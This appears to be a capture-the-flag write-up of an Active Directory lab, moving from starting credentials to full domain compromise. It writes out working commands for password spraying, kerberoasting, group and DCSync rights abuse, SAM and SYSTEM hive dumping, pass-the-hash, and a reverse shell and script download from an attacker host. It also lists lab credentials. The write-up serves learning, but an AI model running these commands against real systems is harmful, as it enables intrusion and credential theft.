<img width="382" height="388" alt="image" src="https://github.com/user-attachments/assets/d87317ee-bebf-4b4a-877d-8d215bec973c" />


Starting creds 

```md
Username: kyoma
Password: FutureGadget17
```


Enumeration

nmap

```bash
nmap -sC -A <ur_target>
```

DC01 nmap results 
```bash
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-21 14:29:52Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: sern.local, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: sern.local, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-21T14:31:06+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=DC01.sern.local
| Not valid before: 2026-10-12T15:53:54
|_Not valid after:  2027-04-13T15:53:54
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
```

FILESRV01 

```bash
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-21T14:42:06+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=FILESRV01.sern.local
| Not valid before: 2026-10-12T16:45:11
|_Not valid after:  2027-04-13T16:45:11
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
Network Distance: 3 hops
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
| smb2-time:
|   date: 2026-12-21T14:41:46
|_  start_date: N/A
```


MSGSRV01

```bash
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-21T14:46:54+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=MSGSRV01.sern.local
| Not valid before: 2026-10-12T18:57:57
|_Not valid after:  2027-04-13T18:57:57
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
Network Distance: 3 hops
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| smb2-time:
|   date: 2026-12-21T14:46:36
|_  start_date: N/A
```

Checking shares of DC01 

```bash
nxc smb 10.1.151.246 -u 'kyoma' -p 'FutureGadget17' --shares
```

![](Pasted%20image%2020261221101625.png)

Shares of FILESV01 

```bash
nxc smb 10.1.176.85 -u 'kyoma' -p 'FutureGadget17' --shares
```

![](Pasted%20image%2020261221101909.png)

Shares of MSGSRV01

```bash
nxc smb 10.1.124.213 -u 'kyoma' -p 'FutureGadget17' --shares
```

![](Pasted%20image%2020261221102029.png)

## Checking users on DC01 

```bash
nxc ldap DC01.sern.local -u 'kyoma' -p 'FutureGadget17' --users
```

![](Pasted%20image%2020261221102955.png)

Checking the password policy 

```bash
nxc ldap DC01.sern.local -u 'kyoma' -p 'FutureGadget17' --pass-pol
```


![](Pasted%20image%2020261221103433.png)

Generating a username file 

```bash
nxc ldap DC01.sern.local -u 'kyoma' -p 'FutureGadget17' --users-export username.txt
```

sprayed passwords against all users but got nothing 

```bash
nxc rdp DC01.sern.local -u username.txt -p 'FutureGadget17'
```

![](Pasted%20image%2020261221113611.png)

Blood-hound data collection 

```bash
nxc ldap DC01.sern.local -u 'kyoma' -p 'FutureGadget17' --bloodhound --collection All --dns-server 10.1.151.246
```

nxc doesn't worked for me so i used rust-hound

```bash
rusthound-ce -d DC01.sern.local -u kyoma@sern.local -p 'FutureGadget17' -z
```

Checking the writable access to the user using bloody Ad (nothing interesting here)

```bash
bloodyAD -d DC01.sern.local -u 'kyoma' -p 'FutureGadget17' -H DC01.sern.local get writable
```


![](Pasted%20image%2020261222064307.png)


Kerberosting 

```bash
nxc ldap DC01.sern.local -u 'kyoma' -p 'FutureGadget17' --kerberoasting kboutpu.txt
```

Got the hash of the SVC_backup

![](Pasted%20image%2020261222074409.png)

Cracked the hash checking shares using the obtained credentials 

```bash
nxc smb DC01.sern.local -u 'SVC_BACKUP' -p 'ibm.2000' --shares
```

![](Pasted%20image%2020261222081816.png)

Checking SYSVOL to see whether admin left any passwords or anything useful there using this command we can download them in XML format 

```bash
nxc smb DC01.sern.local -u 'SVC_BACKUP' -p 'ibm.2000' -M gpp_password
```

![](Pasted%20image%2020261222083528.png)


We have generic write and add self access from SVC_BACKUP to the file management group so we can add a custom user to the group in order to get the privileges.


![](Pasted%20image%2020261222095813.png)

```bash
bloodyAD --host 10.1.151.246 -d DC01.sern.local -u 'svc_backup' -p 'ibm.2000' add groupMember "FILE MANAGEMENT" svc_backup
```

```
[+] svc_backup added to FILE MANAGEMENT
```


To verify 

```bash
labs bloodyAD --host 10.1.151.246 -d DC01.sern.local -u 'svc_backup' -p 'ibm.2000' get membership  svc_backup
```


```bash
distinguishedName: CN=Users,CN=Builtin,DC=sern,DC=local
objectSid: S-1-5-32-545
sAMAccountName: Users

distinguishedName: CN=Domain Users,OU=Groups,DC=sern,DC=local
objectSid: S-1-5-21-2387301235-874641830-263055908-513
sAMAccountName: Domain Users

distinguishedName: CN=File Management,OU=Groups,DC=sern,DC=local
objectSid: S-1-5-21-2387301235-874641830-263055908-1110
sAMAccountName: File Management
```

I Added the user but for now nothing i can do with that user on the group so i moved to the FILESRV01 with the new credentials that we obtained by kerberosting 

Checking shares 

```bash
nxc smb 10.1.176.85 -u 'SVC_BACKUP' -p 'ibm.2000' --shares
```

![](Pasted%20image%2020261222120157.png)

using SVC_backup users credentials we can see HR has READ, Write shares so i connected using smb client 

```bash
impacket-smbclient svc_backup:'ibm.2000'@10.1.176.85
```

![](Pasted%20image%2020261222132457.png)

using HR to read and Dumping the files in the HR 

![](Pasted%20image%2020261222132646.png)

Downloaded applications 

![1013](Pasted%20image%2020261223035337.png)

Got a password from ipython_notebook_config.py, nothing interesting on other files. 


![520](Pasted%20image%2020261223040444.png)

since we got a password we can use to spray the password against all users.

I used netexec to spray the password among other users discovered user nae's password

```bash
nxc rdp 10.1.176.85 -u username.txt -p 'Discoverd pass'
```

![](Pasted%20image%2020261223042642.png)

Checking shares of the user nae

![](Pasted%20image%2020261223044828.png)

Checking winrm access to nae 

```bash
nxc winrm FILESRV01.sern.local -u 'nae' -p 'ChipmunKid314'
```

It shows the user nae has remote management capabilities of FILESRV01 

![](Pasted%20image%2020261223045316.png)


Checking for winrm connection 

```bash 
evil-winrm -i 10.1.176.85 -u 'nae' -p 'ChipmunKid314' 
```

we got a winrm shell on FILESRV01 using nae user 

![](Pasted%20image%2020261223045653.png)

checking for privileges 

![](Pasted%20image%2020261223054215.png)

We can see SVC_BACKUP user is a user in the nae's machine 

![](Pasted%20image%2020261223061822.png)

uploading the invoke-RunasCs.ps1 this is a powershell script same as the RunasCS.exe

![](Pasted%20image%2020261223082708.png)


Uploading  Invoke-RunasCs.ps1 to get a shell as svc_backup, i use to upload this using evil winrm.


![](Pasted%20image%2020261223090159.png)

before we run this we need to setup a listener using nc -lvnp, this commands runs the invoke-runasCs and gives a rev shell to ur listener 

Before u run the full command u need to import that script so run import-module with the power-shell script 

```powershell
Import-Module .\Invoke-RunasCs.ps1
```

```powershell
Invoke-RunasCs -Username svc_backup -Password ibm.2000 -Command cmd.exe -Remote 10.200.148.25:4444 -BypassUac -LogonType 8
```


![](Pasted%20image%2020261223090039.png)

![](Pasted%20image%2020261223090615.png)

So in our current shell we dont have SebackupPrivilege 


![](Pasted%20image%2020261223091654.png)

i established the connection to the SVC_backup using Penelope cuz netcat crashed withing 15 mins 

![](Pasted%20image%2020261224071354.png)

Now we need to figure out a way to get the SeBackupPrivilege

I uploaded the power shell script file called EnableAllTokenPrivs.ps1 this script allows us to enable the disables privilege on SVC_backup

```powershell
iwr "http://10.200.148.25:4444/EnableAllTokenPrivs.ps1" -o EnableAllTokenPrivs.ps1
```

![983](Pasted%20image%2020261224074410.png)

Run the power shell script to enable the SeBackupPrivilege  

so we can see here we enabled the SeBackupPrivilege using powershell script 

```powershell
.\EnableAllTokenPrivs.ps1
```

![](Pasted%20image%2020261224075334.png)


Now we have the privilege to read the SAM so we can use this command to save the SAM and SYSTEM to the directory called C:\windows\temp\

```powershell
reg save HKLM\SAM C:\Windows\Temp\SAM
reg save HKLM\SYSTEM C:\Windows\Temp\SYSTEM
```


![](Pasted%20image%2020261224090225.png)

Listing down to verify we got the files there 

![868](Pasted%20image%2020261224112543.png)



CTRL+D get back to the session and download the files SAM and SYSTEM

```bash
download C:\windows\temp\SAM
download C:\windows\temp\SYSTEM
```


![](Pasted%20image%2020261224092504.png)

Using impacket we can use to read the SAM and SYSTEM and extract the boot key from SYSTEM and using SAM we can dump the local account password hashes 

```bash
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```

now we can clearly see it gives us the NTLM hashes of the users. we got the hash of a user called moeka and lets pass the hash

![](Pasted%20image%2020261224095252.png)

passing the Hash and now shows it works 

```bash
nxc smb 10.1.176.85 -u moeka -H 3db7b1172736f9269dc00118e536a07b
```

```bash
➜  labs nxc smb 10.1.176.85 -u 'moeka' -H 3db7b1172736f9269dc00118e536a07b
SMB           10.1.176.85     445    FILESRV01        [*] Windows Server 2022 Build 20348 x64 (name:FILESRV01) (domain:sern.local) (signing:False) (SMBv1:False)
SMB           10.1.176.85     445    FILESRV01        [+] sern.local\moeka:3db7b1172736f9269dc00118e536a07b
```

Checking for shares of moeka

I tried winrm and RDP access it denied 

![](Pasted%20image%2020261224115811.png)


checking shares for MSGSRV01 using moeka's creds 

![](Pasted%20image%2020261224120309.png)

Checking for RDP and winrm access of MSGSRV01 

![](Pasted%20image%2020261224120716.png)

Got winrm access 

![](Pasted%20image%2020261224120919.png)

got a another password from moeka's desktop file 

![](Pasted%20image%2020261224121140.png)

got winrm access 

![](Pasted%20image%2020261224121909.png)


figuring out what is inetpub ( basically a root web server)

![](Pasted%20image%2020261224121833.png)


I checked the internal ports cuz i wanna find out the specific port that output messager running on.

```powershell
netstat -ano
```

![615](Pasted%20image%2020261224123855.png)

i discovered a folder called output messenger so i did a research what output messenger is, It is a back end server self hosted that helps a internal team to chat have calls, file transfers and do a collab inside an organization's own network (basically a local file transfer and chat app)

I needed to find out what is output messenger server port ( so we can clearly see the port that messenger server runs) so we can figure out whether its in the internal network 


![587](Pasted%20image%2020261224123937.png)



I foung the server is inside the internal network so i use ligolo to pivot 

```powershell
./agent.exe -connect 10.200.148.25:11601 -ignore-cert
```


![](Pasted%20image%2020261224131846.png)


### proxy setup **(do this before u run the agent)**

```bash
sudo ./proxy -selftcert 
```

![](Pasted%20image%2020261224131805.png)


Listing the route and creating a route from the internal network to us 

```bash
ifcreate --name messenger 
route_list
route_add --name messenger --route 240.0.0.1/32 
route_list
```

Establishing the tunnel 

```bash
tunnel_start --tun messenger 
```

![](Pasted%20image%2020261224131831.png)


### port scan of internal network


![](Pasted%20image%2020261224130421.png)

got access to the messenger server and loging in using moeka's creds 


![989](Pasted%20image%2020261224131107.png)


we got a password and a username 

```bash
username = braun
password = ILov3CRTBr4unTube!
```

![1104](Pasted%20image%2020261224131235.png)


checking shares of the user 

```bash
nxc smb MSGRV01 -u braun -p 'ILov3CRTBr4unTube!' --shares 
```

![](Pasted%20image%2020261224132044.png)

checking winrm and rdp 

```bash
nxc winrm MSGRV01 -u braun -p 'ILov3CRTBr4unTube!' 
nxc rpd MSGRV01 -u braun -p 'ILov3CRTBr4unTube!'
```

![](Pasted%20image%2020261224132140.png)

Outbound object controls of the user 

we can see Braun has writeDacl permission to the domain SERN.LOCAL so what does it mean? 
basically this allows u to rewrite the domains security riles and grant themselves whatever the permissions they want its a immediate path to full domain admin compromise 


![960](Pasted%20image%2020261224133234.png)

But to perform DCsynck attack u need to grant yourself the dcsynck permission 

![](Pasted%20image%2020261224135130.png)


Using bloody AD to to add dcsync permission to user braun 

![](Pasted%20image%2020261224140142.png)


Using impacket-secretdump to dump the hashes of the DC

![932](Pasted%20image%2020261224140638.png)


Passing the Admin hash 


![](Pasted%20image%2020261224140924.png)


we have winrm access 

![](Pasted%20image%2020261224141046.png)


winrm access 

![](Pasted%20image%2020261224141156.png)

Getting the final flag 

![](Pasted%20image%2020261224152025.png)

# FULL DOMAIN COMPROMISED 

